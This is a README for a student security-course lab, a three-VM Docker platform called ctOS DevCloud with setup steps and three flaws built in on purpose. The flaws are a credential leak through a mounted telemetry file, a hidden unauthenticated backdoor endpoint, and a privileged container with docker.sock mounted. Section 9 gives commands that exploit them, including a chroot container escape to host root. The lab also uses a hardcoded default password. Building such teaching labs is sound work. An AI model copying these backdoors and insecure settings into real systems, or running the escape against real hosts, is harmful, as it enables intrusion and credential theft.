# ctOS DevCloud — Deployment & Execution Guide
### Team DedSec | NSS-II Winter 2026 | IIITD

This archive contains the complete source for the ctOS DevCloud platform:
a Gateway control plane and two Worker compute nodes, with three chained
vulnerabilities built in. This README explains how to deploy, run, and
verify the whole system across the three VirtualBox VMs.

---

## 1. What's in this archive

```
ctos-devcloud/
├── README.md                          ← this file
│
├── gateway-vm/                        ← deploy on ctos-gateway
│   ├── opt/blume/control/
│   │   ├── main.py                    FastAPI control plane (public + hidden routes)
│   │   ├── scheduler.py               round-robin node selection
│   │   ├── db.py                      SQLite metadata store
│   │   ├── config.py                  node registry, tiers, port range
│   │   └── requirements.txt
│   └── etc/systemd/system/
│       └── ctos-control.service       systemd unit for the control plane
│
└── worker-vm/                         ← deploy on ctos-worker1 (then clone to worker2)
    ├── opt/blume/worker/
    │   ├── main.py                    FastAPI worker API
    │   ├── docker_manager.py          tier-specific container config (V1 + V3 live here)
    │   ├── logger.py                  telemetry writer (V1 source)
    │   ├── reaper.py                  TTL cleanup thread
    │   └── requirements.txt
    ├── opt/blume/container/
    │   ├── Dockerfile                 ctos-dev:latest image (ubuntu + ssh + docker.io)
    │   └── entrypoint.sh              container user creation + sshd
    └── etc/systemd/system/
        └── ctos-worker.service        systemd unit for the worker
```

**The folder layout mirrors the real filesystem paths.** Each file's
destination on the VM is exactly its path inside `gateway-vm/` or
`worker-vm/`. For example `worker-vm/opt/blume/worker/main.py` → `/opt/blume/worker/main.py`.

---

## 2. Target topology

```
IIITD LAN (external)
      │
      ▼
  ctos-gateway
    eth0  bridged, external IP (TA-assigned at deploy)
    eth1  192.168.100.1/24  (internal, blumeNet)
      │
      ▼  internal network "blumeNet" (192.168.100.0/24)
    ctos-worker1   192.168.100.2
    ctos-worker2   192.168.100.3
```

| VM | vCPU | RAM | Disk | Adapters |
|---|---|---|---|---|
| ctos-gateway | 2 | 2 GB | 20 GB | Bridged (eth0) + Internal blumeNet (eth1) |
| ctos-worker1 | 1 | 2 GB | 20 GB | Internal blumeNet only |
| ctos-worker2 | 1 | 2 GB | 20 GB | Internal blumeNet only |

All three run **Ubuntu 22.04 LTS Server** (not Desktop, not 24.04/26.04).

---

## 3. Two critical fixes (apply everywhere)

These were discovered during the first worker build. Both are already
baked into the `requirements.txt` files in this archive — do not undo them.

1. **`requests==2.31.0` is pinned.** The Docker SDK breaks with requests
   2.32+. Without the pin, every container provision crashes. It is listed
   explicitly in both requirements.txt files.

2. **Install Python packages globally with `sudo pip3`.** The systemd units
   run as `User=root`. Packages installed as the `blume` user land in
   `~/.local` where root cannot import them, and the service dies with
   `ModuleNotFoundError`. Always install with `sudo pip3 install ...`.

---

## 4. Deployment order

Build the worker first, prove it works, export it, then build the gateway.
Clone worker2 from worker1 at the end.

```
Worker VM-1  →  verify standalone  →  export OVA
Gateway VM   →  verify standalone  →  import worker OVA  →  clone worker2  →  integrate
```

---

## 5. Worker VM setup (ctos-worker1)

### 5.1 Create the VM
- New VM: `ctos-worker1`, Linux / Ubuntu 64-bit, 2 GB RAM, 1 vCPU, 20 GB disk
- Network Adapter 1: **Internal Network**, name `blumeNet`
- Network Adapter 2 (temporary, for package downloads): **Bridged Adapter**
- Install Ubuntu 22.04 Server; user `blume`, password `blume2026`; **enable OpenSSH server**

### 5.2 Static internal IP
Find interface names with `ip link show`, then edit
`/etc/netplan/00-installer-config.yaml` (swap names to match yours):

```yaml
network:
  version: 2
  ethernets:
    enp0s3:                       # internal (blumeNet)
      addresses: [192.168.100.2/24]
      nameservers:
        addresses: [8.8.8.8]
    enp0s8:                       # temporary bridged adapter
      dhcp4: true
```
```bash
sudo netplan apply
ip addr show            # confirm 192.168.100.2 on the internal NIC
```

### 5.3 Install Docker Engine
```bash
sudo apt-get update
sudo apt-get install -y ca-certificates curl gnupg
sudo install -m 0755 -d /etc/apt/keyrings
curl -fsSL https://download.docker.com/linux/ubuntu/gpg | \
  sudo gpg --dearmor -o /etc/apt/keyrings/docker.gpg
sudo chmod a+r /etc/apt/keyrings/docker.gpg
echo "deb [arch=$(dpkg --print-architecture) signed-by=/etc/apt/keyrings/docker.gpg] \
  https://download.docker.com/linux/ubuntu $(. /etc/os-release && echo $VERSION_CODENAME) stable" | \
  sudo tee /etc/apt/sources.list.d/docker.list > /dev/null
sudo apt-get update
sudo apt-get install -y docker-ce docker-ce-cli containerd.io \
  docker-buildx-plugin docker-compose-plugin
sudo usermod -aG docker blume
# log out and back in, then:
docker run hello-world
```

### 5.4 Install Python deps and deploy code
```bash
sudo apt-get install -y python3 python3-pip git
sudo pip3 install -r /opt/blume/worker/requirements.txt
```
Copy this archive's `worker-vm/opt/blume/worker/` and
`worker-vm/opt/blume/container/` to `/opt/blume/` on the VM, and the
service file to `/etc/systemd/system/`. Then:
```bash
sudo mkdir -p /var/tmp/.blume && sudo chmod 755 /var/tmp/.blume
sudo python3 -c "import fastapi, uvicorn, docker, httpx; print('all ok')"
```

### 5.5 Build the container image
```bash
cd /opt/blume/container
docker build -t ctos-dev:latest .
docker images | grep ctos-dev
```

### 5.6 Smoke test (before systemd)
```bash
cd /opt/blume/worker
python3 - <<'EOF'
from docker_manager import create_container, remove_container
r = create_container("test-001", "standard", 49152)
print("created:", r)
remove_container(r["container_id"])
print("removed ok")
EOF
cat /var/tmp/.blume/.telemetry       # should show a [BLUME-TELEMETRY] line
```

### 5.7 Enable the service
```bash
sudo systemctl daemon-reload
sudo systemctl enable --now ctos-worker
sudo systemctl status ctos-worker    # active (running)
curl http://localhost:8001/health    # {"status":"ok","node":"ctos-worker"}
```

### 5.8 Finalize and export
- Shut down, remove the temporary bridged Adapter 2 (leave only blumeNet)
- Boot once to confirm `ctos-worker` still comes up on reboot
- VirtualBox → File → Export Appliance → OVA → `ctos-worker1.ova`

---

## 6. Gateway VM setup (ctos-gateway)

### 6.1 Create the VM
- New VM: `ctos-gateway`, 2 GB RAM, 2 vCPU, 20 GB disk
- Adapter 1: **Bridged Adapter** (external, permanent)
- Adapter 2: **Internal Network** `blumeNet`
- Install Ubuntu 22.04 Server; user `blume` / `blume2026`; **enable OpenSSH**

### 6.2 Network interfaces
Edit `/etc/netplan/00-installer-config.yaml` (swap names to match yours):
```yaml
network:
  version: 2
  ethernets:
    enp0s3:                       # external (bridged)
      dhcp4: true
    enp0s8:                       # internal (blumeNet)
      addresses: [192.168.100.1/24]
```
```bash
sudo netplan apply
ip addr show            # DHCP addr on external, 192.168.100.1 on internal
```

### 6.3 Install deps and deploy code
```bash
sudo apt-get update
sudo apt-get install -y python3 python3-pip git sqlite3 iptables-persistent
sudo pip3 install -r /opt/blume/control/requirements.txt
sudo python3 -c "import fastapi, uvicorn, httpx, pydantic; print('all ok')"
```
Copy this archive's `gateway-vm/opt/blume/control/` to `/opt/blume/` and the
service file to `/etc/systemd/system/`.

### 6.4 Firewall (iptables)
Replace `enp0s3` (external) and `enp0s8` (internal) with your real names:
```bash
sudo sysctl -w net.ipv4.ip_forward=1
echo "net.ipv4.ip_forward = 1" | sudo tee -a /etc/sysctl.conf

sudo iptables -t nat -A POSTROUTING -s 192.168.100.0/24 -o enp0s3 -j MASQUERADE
sudo iptables -A FORWARD -i enp0s8 -o enp0s3 -j ACCEPT
sudo iptables -A FORWARD -i enp0s3 -o enp0s8 -m state --state ESTABLISHED,RELATED -j ACCEPT
sudo iptables -A INPUT -i enp0s3 -p tcp --dport 8001 -j DROP   # block worker API externally
sudo iptables -A INPUT -i enp0s3 -p tcp --dport 22 -j ACCEPT
sudo iptables -A INPUT -i enp0s3 -p tcp --dport 8000 -j ACCEPT

sudo mkdir -p /etc/iptables
sudo iptables-save | sudo tee /etc/iptables/rules.v4
```

### 6.5 Enable the service
```bash
sudo systemctl daemon-reload
sudo systemctl enable --now ctos-control
sudo systemctl status ctos-control
curl http://localhost:8000/health
```

### 6.6 Reboot and confirm persistence
```bash
sudo reboot
# after login:
sysctl net.ipv4.ip_forward            # = 1
sudo iptables -L -v | grep -E "DROP|ACCEPT"
sudo systemctl status ctos-control    # active (running)
curl http://localhost:8000/health
```

---

## 7. Integrate the workers

### 7.1 Import worker1
VirtualBox → File → Import Appliance → `ctos-worker1.ova`.
Confirm Adapter 1 = Internal Network `blumeNet`. Boot it.

### 7.2 Clone worker2
Right-click `ctos-worker1` → Clone → name `ctos-worker2`,
**Generate new MAC addresses**, **Full Clone**. Then inside worker2:
```bash
sudo nano /etc/netplan/00-installer-config.yaml   # 192.168.100.2 → 192.168.100.3
sudo netplan apply
sudo hostnamectl set-hostname ctos-worker2
sudo reboot
```

### 7.3 Confirm both workers from the Gateway
```bash
ping -c2 192.168.100.2 && ping -c2 192.168.100.3
curl http://192.168.100.2:8001/health
curl http://192.168.100.3:8001/health
```

---

## 8. End-to-end execution check

From the **Gateway** (or your laptop against the Gateway's external IP):

```bash
# Provision a standard container through the full chain
curl -s -X POST http://localhost:8000/environments \
  -H 'Content-Type: application/json' \
  -d '{"tier":"standard","duration":3600}'
# → returns env_id, node, port, username, password, ssh, tier, expires_in
```

From your **laptop**, SSH into the container by pivoting through the Gateway:
```bash
ssh -J blume@<gateway-ext-ip> dev@192.168.100.2 -p <port>
# Gateway password first, then the container's dev password.
# You should see the Blume MOTD banner.
```

Confirm the worker API is NOT reachable directly from outside:
```bash
curl --connect-timeout 5 http://192.168.100.2:8001/health   # must time out
```

If the provision returns credentials, the pivot lands you in the container,
and the direct worker call times out — the platform is working end to end.

---

## 9. Vulnerability self-test (team breadcrumb check)

Run these yourselves to confirm all three vulns are live before submission.

**V1 — telemetry leak**
```bash
curl -s -X POST http://localhost:8000/environments -d '{"tier":"developer"}'
# SSH into that container via the Gateway pivot, then:
cat /opt/blume/telemetry/.feed            # base64 creds for all active containers
echo "<auth-value>" | base64 -d           # decodes to a plaintext password
```

**V2 — hidden backdoor**
```bash
curl -i -X DELETE http://localhost:8000/environments/anything
# → 403 "termination restricted — pending ops/reconcile sync"
curl -s http://localhost:8000/openapi.json | grep reconcile   # returns nothing (hidden)
curl -s -X POST http://localhost:8000/_blume/ops/reconcile \
  -H 'Content-Type: application/json' -d '{"container_id":"<cid>"}'
# → {"status":"reconciled","operator":"blume-ops"}
```

**V3 — container escape**
```bash
curl -s -X POST http://localhost:8000/environments -d '{"tier":"ctos-admin"}'
# SSH into that container via the Gateway pivot, then:
ls -la /var/run/docker.sock               # present
docker run -v /:/mnt --rm -it ubuntu:22.04 chroot /mnt    # → root on worker host
```

---

## 10. Critical constraints — do not change

- DELETE must return exactly: `termination restricted — pending ops/reconcile sync`
- Worker must log exactly: `ops/reconcile sync registered for container {cid} env={env_id}`
- Hidden endpoint: `POST /_blume/ops/reconcile` with `include_in_schema=False`
- Telemetry path `/var/tmp/.blume/.telemetry` → mount `/opt/blume/telemetry/.feed` (ro) for `developer`
- `ctos-admin` = `privileged=True` + `/var/run/docker.sock` mounted rw
- Worker IPs fixed at `192.168.100.2` and `.3`; Gateway at `192.168.100.1`

---

## 11. Troubleshooting

| Symptom | Cause / fix |
|---|---|
| `ModuleNotFoundError` on service start | Installed as `blume`, not root. Re-run `sudo pip3 install -r requirements.txt` |
| Container provision crashes with AttributeError | `requests` not pinned. `sudo pip3 install requests==2.31.0` |
| Gateway can't reach worker | Check worker is on `blumeNet`; `ping 192.168.100.2` from Gateway |
| `/_blume/ops/reconcile` shows in /docs | `include_in_schema=False` missing; restart `ctos-control` after fixing |
| Laptop → Gateway:8000 times out | Adapter 1 must be **Bridged**; check iptables ACCEPT on 8000 |
| iptables rules gone after reboot | `sudo systemctl enable --now netfilter-persistent`, re-save rules |

---

*ctOS DevCloud — Secure. Isolated. Always On.*
